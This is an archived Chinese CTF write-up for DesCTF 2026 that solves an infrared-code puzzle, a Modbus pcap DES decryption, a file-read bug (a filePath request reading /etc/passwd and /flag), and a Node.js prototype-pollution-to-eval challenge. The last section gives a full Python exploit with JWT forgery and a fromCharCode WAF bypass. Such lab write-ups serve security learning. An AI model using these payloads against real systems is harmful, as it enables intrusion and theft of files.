---
title: DesCTF 2026 WP
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/desctf-2026-wp
published_at: '2026-03-15'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: 一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上：
  16 对应 Up
license: 版权归原作者所有
content_hash: sha256:2d5fcae4042344fe09f1ceb230c4bd0210942344e0833f7c04f8a25a4f7995d5
---

> **原文标题**：DesCTF 2026 WP
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/desctf-2026-wp>
> **发布日期**：2026-03-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2026-03-15*

更新于
*2026-03-
15*

作者
*ENOCH*

*24~30 分钟*
阅读

> 一个小队去打，最终是拿了三等奖（总榜第五）

## **Misc**

### **infrared_code**

题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图

先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上：

- `16` 对应 `Up`
- `17` 对应 `Down`
- `18` 对应 `Right`
- `19` 对应 `Left`
- `15` 对应 `OK`

其余操作直接丢掉

电视输入字符的逻辑本质上就是：用方向键移动焦点，按一次 `OK` 选中当前字符

所以把整串有效操作按 `OK` 分段，每一段就代表“移动到某个位置并确认一次”

按这个思路去还原，前面很快就能拼出一串很像 flag 的文本：

```
FLAG1NFR4RE93DISFUN
```

中间那段 `E93D` 很不自然，问题出在题目给的那张输入界面截图上

顶部还有一排功能键，其中有一个非常关键：删除

把这一步考虑进去之后，原来的就会修正成：

```
FLAG1NFR4R3DISFUN
```

最后转成题目要求的小写格式即可得到 flag

### **Wireshark**

大量 502 端口 通信，所以基本可以确定这是 Modbus/TCP

`192.168.100.10` 是主站

`192.168.100.101 / 102 / 103` 是三台从站

`192.168.100.10` 对 `192.168.100.101` 发了一条 `03` 读保持寄存器请求：

```
请求: 03 7530 0004
响应: 03 08 53 37 43 4f 4d 4d 30 31
```

把后面的字节转成 ASCII，就是：

```
S7COMM01
```

看起来像是密钥

继续往后翻，会看到 `192.168.100.10 -> 192.168.100.101` 发了几条 功能码 08 的报文，里面夹着 6 组长度刚好为 8 字节 的数据：

```
ded7825ede4fd19c
9f37371c37c6fa2d
54e6fe2801f0df1d
763175a586db1c62
9efa82d0f8eacb41
7b4419392b4a6aa8
```

拼起来就是：

```
ded7825ede4fd19c9f37371c37c6fa2d54e6fe2801f0df1d763175a586db1c629efa82d0f8eacb417b4419392b4a6aa8
```

看到这里基本就很明显了：

- 数据块长度是 8 字节
- 前面刚好又读出了一个 8 字节字符串 `S7COMM01`

这种组合很像 DES 的 ECB 分组密文

```python
from Crypto.Cipher import DES
​
cipher_hex = (
    "ded7825ede4fd19c"
    "9f37371c37c6fa2d"
    "54e6fe2801f0df1d"
    "763175a586db1c62"
    "9efa82d0f8eacb41"
    "7b4419392b4a6aa8"
)
​
key = b"S7COMM01"
ciphertext = bytes.fromhex(cipher_hex)
​
cipher = DES.new(key, DES.MODE_ECB)
plaintext = cipher.decrypt(ciphertext)
​
pad_len = plaintext[-1]
plaintext = plaintext[:-pad_len]
​
print(plaintext.decode())
```

## **Web**

### **Baby Java**

在 `app.js` 里发现 API 定义

```javascript
post_downLoad:function(e){
    return V.post("".concat(K,"/waterToDeclareWithAttachment/downLoad"),e,{
        responseType:"blob",
        headers:{"Content-Type":"application/json"}
    })
}
```

猜测参数，构造数据包

```
POST /ZGXT/waterToDeclareWithAttachment/downLoad HTTP/1.1
Host: xxx
Content-Type: application/json

{"filePath": "/etc/passwd"}
```

读取成功，然后读取flag即可 `{"filePath": "/flag"}`

flag{d4477531-556b-4f1d-a1fc-233496381458}

### **NoteHub**

题目给出了一份 `source.js` 源码，是一个基于 Node.js 的笔记应用，核心逻辑位于 `Notes` 类中

```javascript
class Notes {
    // ...
    addNote(id, author, content) {
        this.note[(id).toString()] = {
            "author": author,
            "content": content
        };
        if (id) {
            undefsafe(this.note, id + '.author', author);
            let commands = {
                "runner": "1+1",
            };
            for (let index in commands) {
                eval(commands[index]);
            }
        }
    }
    // ...
}
```

分析 `addNote` 函数，发现两处关键点。一是使用了 `undefsafe` 库对属性赋值，二是存在 `eval` 执行代码

由于 `id` 是可控的，我们可以通过构造 `id` 为 `a.constructor.prototype` 来指向 `Object.prototype`

当 `undefsafe` 执行时，拼接的路径变为 `a.constructor.prototype.author`，从而将 `author` 的内容写入到 `Object.prototype.author` 中

接下来代码遍历 `commands` 对象并执行 `eval`

```javascript
for (let index in commands) {
    eval(commands[index]);
}
```

由于 `commands` 继承自 `Object.prototype`，遍历时会获取到我们刚才污染的 `author` 属性，进而将其内容作为代码传入 `eval` 执行

要利用这个漏洞，首先需要通过 JWT 验证。可以通过暴力破解得到题目使用的密钥是 `aB3x`

随后构造 Payload。由于测试发现题目环境存在 WAF，过滤了 `require`、`fs` 等关键字，利用 `"".constructor.fromCharCode` 动态生成字符串来绕过

攻击思路为：加载 `fs` 模块，读取 `/flag` 内容，并写入到 Web 可访问的静态目录（如 `public/flag.txt`）

最终的利用脚本如下

```python
import jwt
import requests
import time

TARGET_IP = ""
TARGET_PORT = ""
SECRET = "aB3x"

URL = f"http://{TARGET_IP}:{TARGET_PORT}/write"
BASE_URL = f"http://{TARGET_IP}:{TARGET_PORT}/"

def get_char_codes(text):
    return ", ".join(str(ord(c)) for c in text)

base = '("".constructor.fromCharCode)'

s_process = base + "(" + get_char_codes('process') + ")"
s_mainModule = base + "(" + get_char_codes('mainModule') + ")"
s_require = base + "(" + get_char_codes('require') + ")"
s_fs = base + "(" + get_char_codes('fs') + ")"
s_readFileSync = base + "(" + get_char_codes('readFileSync') + ")"
s_writeFileSync = base + "(" + get_char_codes('writeFileSync') + ")"
s_flag_path = base + "(" + get_char_codes('/flag') + ")"
s_out_path = base + "(" + get_char_codes('public/flag.txt') + ")"

js_lines = []
js_lines.append(f"var p ={s_process};")
js_lines.append("if(!this[p]) this[p] = process;")
js_lines.append(f"var m = this[p][{s_mainModule}];")
js_lines.append(f"var r = m[{s_require}];")
js_lines.append(f"var fs = r({s_fs});")

js_lines.append(f"try {{ var content = fs[{s_readFileSync}]({s_flag_path}); fs[{s_writeFileSync}]({s_out_path}, content); }} catch(e) {{ fs[{s_writeFileSync}]({s_out_path}, e.toString()); }}")

js_body = "\\n".join(js_lines)
body_codes = get_char_codes(js_body)
s_body = base + "(" + body_codes + ")"
s_constructor = base + "(" + get_char_codes('constructor') + ")"

js_payload = f"""
try {{
    var c ={s_constructor};
    var F = ""["sub"][c];
    F({s_body})();
}} catch(e) {{}}
"""
js_payload = " ".join(js_payload.split())

token = jwt.encode({
    "username": "admin",
    "iat": int(time.time()),
    "exp": int(time.time()) + 3600
}, SECRET, algorithm="HS256")
cookies = {'token': token}

try:
    requests.post(URL, cookies=cookies, json={"id": "a", "author": "init", "content": "init"}, timeout=2)
except: pass

data = {
    "id": "a.constructor.prototype",
    "author": js_payload,
    "content": "pwn"
}

try:
    print(f"Sending payload to{URL}...")
    requests.post(URL, cookies=cookies, json=data, timeout=5)
except: pass

time.sleep(2)

try:
    r = requests.get(BASE_URL + "flag.txt")
    if r.status_code == 200:
        print(f"FLAG:{r.text.strip()}")
    else:
        print(f"Failed to retrieve flag:{r.status_code}")
except: pass
```

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

记第二届腾讯云智能渗透挑战赛](/archives/tencent-pentration)
[上一篇

HTB Sauna](/archives/htb-sauna)
